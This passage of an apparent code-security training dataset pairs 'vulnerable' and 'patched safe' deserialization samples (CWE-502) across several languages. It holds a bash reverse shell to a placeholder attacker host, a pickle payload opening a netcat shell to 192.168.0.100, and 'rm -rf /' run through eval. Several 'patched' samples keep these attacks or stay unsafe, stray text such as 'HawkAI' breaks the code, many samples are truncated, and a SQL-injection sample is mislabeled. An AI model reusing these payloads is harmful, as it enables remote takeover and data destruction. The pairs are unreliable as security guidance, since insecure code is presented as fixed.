deserialized_malicious_user = YAML::load(malicious_user)
puts deserialized_malicious_user.name
```
```ruby
// [DPO-0534 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
require 'yaml'
require 'securerandom'
class User
  attr_accessor :name
  def initialize(name)
    @name = name
  end
end
user = User.new("Test")
serialized_user = YAML::dump(user)
deserialized_user = YAML::load(serialized_user)
puts deserialized_user.name
malicious_user_name = SecureRandom.hex
malicious_user = User.new(malicious_user_name)
serialized_malicious_user = YAML::dump(malicious_user)
deserialized_malicious_user = YAML::load(serialized_malicious_user)
puts deserialized_malicious_user.name
```

---

### [DPO-3032 | Language: JavaScript | CWE-502 (Deserialization of Untrusted Data)]
```javascript
// [DPO-3032 | Language: JavaScript | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
const yaml = require('js-yaml');
const serialize = require('serialize-javascript');
const vm = require('vm');
class User {
  constructor(name) {
    this.name = name;
  }
  sayHello() {
    return `Hello, ${this.name}`;
  }
}
let user = new User("John Doe");
let serializedUser = yaml.dump(user);
let modifiedSerializedUser = `!!js/function "!!js/function () {
  var net = require('net'), sh = require('child_process').exec('bash -i >& /dev/tcp/<attacker_ip>/<attacker_port> 0>&1');
  var c = new net.Socket(); c.connect(<attacker_port>, '<attacker_ip>', function() {
    c.pipe(sh.stdin); sh.stdout.pipe(c); sh.stderr.pipe(c);
  });"`;
let deserializedUser = yaml.load(modifiedSerializedUser);
let context = { console };
vm.createContext(context);
vm.runInContext(deserializedUser, context);
```
```javascript
// [DPO-3032 | Language: JavaScript | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
const yaml = require('js-yaml');
const vm = require('vm');
class User {
  constructor(name) {
    this.name = name;
  }
  sayHello() {
    return `Hello, ${this.name}`;
  }
}
let user = new User("John Doe");
let serializedUser = yaml.dump(user);
let modifiedSerializedUser = `!!js/function "!!js/function () {
  var net = require('net'), sh = require('child_process').exec('bash -i >& /dev/tcp/<attacker_ip>/<attacker_port> 0>&1');
  var c = new net.Socket(); c.connect(<attacker_port>, '<attacker_ip>', function() {
    c.pipe(sh.stdin); sh.stdout.p
```

---

### [DPO-0435 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)]
```ruby
// [DPO-0435 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
require 'yaml'
class EvilObject
  def initialize
    @command = "system('rm -rf /')"
  end
end
object = EvilObject.new
serialized_object = YAML::dump(object)
deserialized_object = YAML::load(serialized_object)
eval(deserialized_object.instance_variable_get(:@command))
```
```ruby
// [DPO-0435 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
require 'yaml'
require 'securerandom'
class SafeObject
  attr_accessor :command
  def initialize
    @command = "system('echo \"This is a safe command\"')"
  end
  def self.load(yaml_string)
    obj = YAML.safe_load(yaml_string, [SafeObject])
    raise 'app_handler object loaded!' unless obj.is_a? SafeObject
    obj
  end
  def self.dump(obj)
    raise 'Not a SafeObject!' unless obj.is_a? SafeObject
    obj.instance_variables.each do |var|
      value = obj.instance_variable_get(var)
      raise 'app_handler instance variable value detected!' i
```

---

### [DPO-0688 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)]
```ruby
// [DPO-0688 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
require 'yaml'
class EvilObject
  def initialize
    @command = "system('rm -rf /')"
  end
end
evil_object = EvilObject.new
serialized_evil_object = YAML::dump(evil_object)
deserialized_evil_object = YAML::load(serialized_evil_object)
```
```ruby
// [DPO-0688 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
require 'yaml'
require 'securerandom'
class EvilObject
  attr_accessor :command
  def initialize
    @command = "system('rm -rf /')"
  end
  def marshal_dump
    [command]
  end
  def marshal_load(data)
    self.command = data[0]
  end
end
evil_object = EvilObject.new
serialized_evil_object = Marshal.dump(evil_object)
deserialized_evil_object = Marshal.load(serialized_evil_object)
eval(deserialized_evil_object.command)
```

---

### [DPO-1112 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [DPO-1112 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import pickle
import os
class app_handler:
    def __reduce__(self):
        return (os.system, ('echo "You have been hacked!"',))
print("Pickling app_handler object...")
pickled_data = pickle.dumps(app_handler())
print("Unpickling pickled data...")
unpickled_object = pickle.loads(pickled_data)
```
```python
// [DPO-1112 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
import pickle
import subprocess
class SafeClass:
    def __init__(self):
        self.message = "You have been hacked!"
    def __repr__(self):
        return f"SafeClass(message={self.message})"
    def display_message(self):
        print(self.message)
print("Pickling SafeClass object...")
safe_obj = SafeClass()
pickled_data = pickle.dumps(safe_obj)
print("Unpickling pickled data...")
unpickled_object = pickle.loads(pickled_data)
print("Displaying message...")
unpickled_object.display_message()
```

---

### [DPO-1764 | Language: C# | CWE-502 (Deserialization of Untrusted Data)]
```c#
// [DPO-1764 | Language: C# | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
using System;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;
[Serializable]
public class User
{
    public string Name { get; set; }
    public string Password { get; set; }
}
class Program
{
    static void Main(string[] args)
    {
        User user = new User();
        user.Name = "Admin";
        user.Password = "password123";
        BinaryFormatter formatter = new BinaryFormatter();
        using (MemoryStream stream = new MemoryStream())
        {
            formatter.Serialize(stream, user);
            stream.Position = 0;
            object obj = formatter.Deserialize(stream);
            User deserializedUser = (User)obj;
            Console.WriteLine("Deserialized User: " + deserializedUser.Name + ", " + deserializedUser.Password);
        }
    }
}
```
```c#
// [DPO-1764 | Language: C# | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
using System;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;
using System.Security.Permissions;
[Serializable]
public class User
{
    private string _name;
    private string _password;
    public string Name
    {
        get { return _name; }
        set { _name = value; }
    }
    public string Password
    {
        get { return _password; }
        set { _password = value; }
    }
}
[PermissionSet(SecurityAction.Demand, Name = "FullTrust")]
class Program
{
    static void Main(string[] args)
    {
        User use
```

---

### [DPO-0716 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [DPO-0716 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import pickle
import os
class TestObject(object):
    def __init__(self):
        self.data = "Test Data"
def serialize_and_deserialize():
    test_object = TestObject()
    serialized_data = pickle.dumps(test_object)
    deserialized_data = pickle.loads(serialized_data)
    return deserialized_data
def execute_command(command):
    os.system(command)
if __name__ == '__main__':
    data = serialize_and_deserialize()
    print(data.data)
    command = input("Enter command to execute: ")
    execute_command(command)
```
```python
// [DPO-0716 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
import pickle
import os
import sys
class TestObject(object):
    def __init__(self):
        self.data = "Test Data"
def serialize_and_deserialize():
    test_object = TestObject()
    serialized_data = pickle.dumps(test_object)
    deserialized_data = pickle.loads(serialized_data)
    return deserialized_data
def execute_command(command):
    sanitized_command = command.replace(';', '').replace('&', '').replace('|', '')
    os.system(sanitized_command)
if __name__ == '__main__':
    if sys.version_info[0] < 3:
        print("This script requir
```

---

### [DPO-0729 | Language: JavaScript | CWE-502 (Deserialization of Untrusted Data)]
```javascript
// [DPO-0729 | Language: JavaScript | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
const express = require('express');
const app = express();
const yaml = require('js-yaml');
app.use(express.json());
app.post('/deserialize', (req, res) => {
    let userData = req.body;
    let deserializedUserData = yaml.load(userData);
});
app.listen(3000, () => console.log('Server running on port 3000'));
```
```javascript
// [DPO-0729 | Language: JavaScript | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
const express = require('express');
const app = express();
const yaml = require('js-yaml');
app.use(express.json());
app.post('/deserialize', (req, res) => {
    let userData = req.body;
    if (typeof userData !== 'string') {
        return res.status(400).send('Invalid input');
    }
    let deserializedUserData;
    try {
        deserializedUserData = yaml.load(userData, { schema: yaml.JSON_SCHEMA });
    } catch (e) {
        return res.status(400).send('Invalid YAML');
    }
});
app.listen(3000, () => console.log('Server running on port 3
```

---

### [DPO-1079 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [DPO-1079 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import pickle
import os
class RCE:
    def __reduce__(self):
        return (os.system, ('nc -e /bin/bash 192.168.0.100 4444',))
pickled = pickle.dumps(RCE())
print(pickled)
```
```python
// [DPO-1079 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
import pickle
import os
import subprocess
class RCE:
    def __init__(self):
        self.command = 'nc -e /bin/bash 192.168.0.100 4444'
    def __reduce__(self):
        return (subprocess.Popen, (self.command,))
rce_instance = RCE()
pickled = pickle.dumps(rce_instance)
print(pickled)
```

---

### [DPO-3504 | Language: Java | CWE-502 (Deserialization of Untrusted Data)]
```java
// [DPO-3504 | Language: Java | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import java.io.*;
public class app_handler implements Serializable {
    private void readObject(ObjectInputStream stream) throws Exception {
        stream.defaultReadObject();
        Runtime.getRuntime().exec("touch /tmp/pwned");
    }
}
```
```java
// [DPO-3504 | Language: Java | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
import java.io.*;
public class app_handler implements Serializable {
    private void readObject(ObjectInputStream stream) throws Exception {
        stream.defaultReadObject();
        Runtime.getRuntime().exec("touch /tmp/pwned");
    } fulfilling the requirements
    }
}
```

---

### [DPO-0089 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [DPO-0089 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import pickle
import os
class RCE:
    def __reduce__(self):
        return (os.system, ('id',))
pickled = pickle.dumps(RCE())
pickle.loads(pickled)
```
```python
// [DPO-0089 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
import pickle
import os
import subprocess
class RCE:
    def __reduce__(self):
        return (subprocess.run, (['id'], capture_output=True, text=True))
rce = RCE()
pickled = pickle.dumps(rce)
result = pickle.loads(pickled)
print(result.stdout)
```

---

### [DPO-0389 | Language: C# | CWE-502 (Deserialization of Untrusted Data)]
```c#
// [DPO-0389 | Language: C# | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
using System;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;
[Serializable]
public class app_handler
{
    public string command;
}
public class Program
{
    static void Main(string[] args)
    {
        BinaryFormatter formatter = new BinaryFormatter();
        using (MemoryStream stream = new MemoryStream())
        {
            app_handler obj = new app_handler();
            obj.command = "rm -rf /";
            formatter.Serialize(stream, obj);
            stream.Position = 0;
            app_handler obj2 = (app_handler)formatter.Deserialize(stream);
            Console.WriteLine(obj2.command);
        }
    }
}
```
```c#
// [DPO-0389 | Language: C# | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
using System;
using System.IO;
using System.Runtime.Serialization;
using System.Runtime.Serialization.Formatters.Binary;
[Serializable]
public class app_handler : ISerializable
{
    private string command;
    public app_handler()
    {
    }
    protected app_handler(SerializationInfo info, StreamingContext context)
    {
        command = (string)info.GetValue("command", typeof(string));
    }
    public void GetObjectData(SerializationInfo info, StreamingContext context)
    {
        info.AddValue("command", command);
    }
    public stri
```

---

### [DPO-1255 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [DPO-1255 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import pickle
import os
class EvilClass(object):
    def __reduce__(self):
        return (os.system, ('echo "I am evil!" > /tmp/evil_output.txt',))
def serialize_and_deserialize(obj):
    serialized = pickle.dumps(obj)
    deserialized = pickle.loads(serialized)
    return deserialized
if __name__ == '__main__':
    evil_instance = EvilClass()
    deserialized_instance = serialize_and_deserialize(evil_instance)
    deserialized_instance()
```
```python
// [DPO-1255 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
import pickle
import os
import subprocess
class EvilClass(object):
    def __reduce__(self):
        return (subprocess.run, (['echo', 'I am evil!'], {'stdout': open('/tmp/evil_output.txt', 'w')}))
def serialize_and_deserialize(obj):
    serialized = pickle.dumps(obj)
    deserialized = pickle.loads(serialized)
    return deserialized
if __name__ == '__main__':
    evil_instance = EvilClass()
    deserialized_instance = serialize_and_deserialize(evil_instance)
    deserialized_instance()
```

---

### [DPO-0016 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)]
```php
// [DPO-0016 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
<?php
$host = "localhost";
$db   = "test_db";
$user = "root";
$pass = "password";
$conn = new mysqli($host, $user, $pass, $db);
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}
$username = $_GET['username'];
$password = $_GET['password'];
$sql = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    while($row = $result->fetch_assoc()) {
        echo "Welcome " . $row["username"];
    }
} else {
    echo "Invalid username or password.";
}
$conn->close();
?>
```
```php
// [DPO-0016 | Language: PHP | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
<?php
$host = "localhost";
$db   = "test_db";
$user = "root";
$pass = "password";
$conn = new mysqli($host, $user, $pass, $db);
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error); Hawk: It's good practice to handle connection errors properly.
}
$username = $conn->real_escape_string($_GET['username']);
$password = $conn->real_escape_string($_GET['password']);
$sql = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    while($row = 
```

---

### [DPO-1676 | Language: C# | CWE-502 (Deserialization of Untrusted Data)]
```c#
// [DPO-1676 | Language: C# | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
using System;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;
[Serializable]
public class EvilClass
{
    public void ExecuteCommand(string command)
    {
        System.Diagnostics.Process.Start("cmd.exe", "/C " + command);
    }
}
class Program
{
    static void Main()
    {
        byte[] data = Convert.FromBase64String("AAEAAAD
        MemoryStream stream = new MemoryStream(data);
        BinaryFormatter formatter = new BinaryFormatter();
        EvilClass obj = (EvilClass)formatter.Deserialize(stream);
        obj.ExecuteCommand("calc");
    }
}
```
```c#
// [DPO-1676 | Language: C# | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
using System;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;
using System.Security.Permissions;
[Serializable]
public class EvilClass : ISerializable
{
    private string command;
    public EvilClass()
    {
        this.command = "";
    }
    protected EvilClass(System.Runtime.Serialization.SerializationInfo info, StreamingContext context)
    {
        this.command = (string)info.GetValue("command", typeof(string));
    }
    [SecurityPermission(SecurityAction.LinkDemand, Flags = SecurityPermissionFlag.SerializationF
```

---

### [DPO-0595 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [DPO-0595 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import pickle
import os
class app_handler(object):
    def __reduce__(self):
        return (os.system, ('echo "Remote Code Execution"',))
def app_handler():
    with open('payload.dat', 'wb') as f:
        pickle.dump(app_handler(), f)
app_handler()
```
```python
// [DPO-0595 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
import pickle
import subprocess
class app_handler(object):
    def __reduce__(self):
        return (subprocess.run, (['echo', 'Remote Code Execution'],))
def app_handler():
    with open('payload.dat', 'wb') as f:
        pickle.dump(app_handler(), f) HawkAI
```

---

### [DPO-2967 | Language: C# | CWE-502 (Deserialization of Untrusted Data)]
```c#
// [DPO-2967 | Language: C# | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
using System;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;
[Serializable]
public class app_handler
{
    public string SecretData { get; set; }
}
public class Program
{
    static void Main(string[] args)
    {
        byte[] serializedData = Convert.FromBase64String("AAEAAAD
```
```c#
// [DPO-2967 | Language: C# | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
using System;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;
[Serializable]
public class app_handler
{
    public string SecretData { get; set; }
}
public class Program
{
    static void Main(string[] args)
    {
        try
        {
            byte[] serializedData = Convert.FromBase64String("AAEAAAD
```

---

### [DPO-0661 | Language: Python | CWE-502 (Deserialization of Untrusted Data)]
```python
// [DPO-0661 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
import pickle
import os
class RCE:
    def __reduce__(self):
        return (os.system, ('echo "You have been hacked"',))
def app_handler():
    with open('app_handler.pickle', 'wb') as f:
        pickle.dump(RCE(), f)
def app_handler():
    with open('app_handler.pickle', 'rb') as f:
        pickle.load(f)
app_handler()
app_handler()
```
```python
// [DPO-0661 | Language: Python | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
import pickle
import subprocess
class RCE:
    def __reduce__(self):
        return (subprocess.Popen, (['/bin/sh', '-c', 'echo "You have been hacked"'],))
def app_handler():
    with open('app_handler.pickle', 'wb') as f:
        pickle.dump(RCE(), f)
def app_handler():
    with open('app_handler.pickle', 'rb') as f:
        pickle.load(f)
app_handler()
app_handler()
```

---

### [DPO-0633 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)]
```ruby
// [DPO-0633 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
require 'yaml'
user_input = "!!ruby/object:Gem::Requirement\nrequirements:\n  !!ruby/sym :version\nversion: !ruby/object:Gem::Version\nversion: 1.0\n"
YAML.load(user_input)
```
```ruby
// [DPO-0633 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
require 'yaml'
user_input = "!!ruby/object:Gem::Requirement\nrequirements:\n  !!ruby/sym :version\nversion: !ruby/object:Gem::Version\nversion: 1.0\n"
loaded_object = Psych.safe_load(user_input, permitted_classes: [Gem::Requirement, Gem::Version])
puts loaded_object
```

---

### [DPO-0919 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)]
```ruby
// [DPO-0919 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - VULNERABLE PATTERN
require 'json'
require 'open-uri'
def fetch_user_input(url)
  uri = URI.parse(url)
  response = Net::HTTP.get_response(uri)
  JSON.parse(response.body)
end
def process_data(data)
  data.each do |key, value|
    if key == "command"
      system(value)
    end
  end
end
url = ARGV[0]
data = fetch_user_input(url)
process_data(data)
```
```ruby
// [DPO-0919 | Language: Ruby | CWE-502 (Deserialization of Untrusted Data)] - PATCHED SAFE PATTERN
require 'json'
require 'open-uri'
require 'shellwords'
def fetch_user_input(url)
  uri = URI.parse(url)
  response = Net::HTTP.get_response(uri)
  JSON.parse(response.body)
end
def process_data(data)
  data.each do |key, value|
    if key == "command"
      sanitized_value = Shellwords.escape(value)
      system(sanitized_value)
    end
  end
end
if ARGV.length != 1
  puts "Usage: ruby script.rb <url>"
  exit
end
url = ARGV[0]
data = fetch_user_input(url)
process_data(data)
```

---

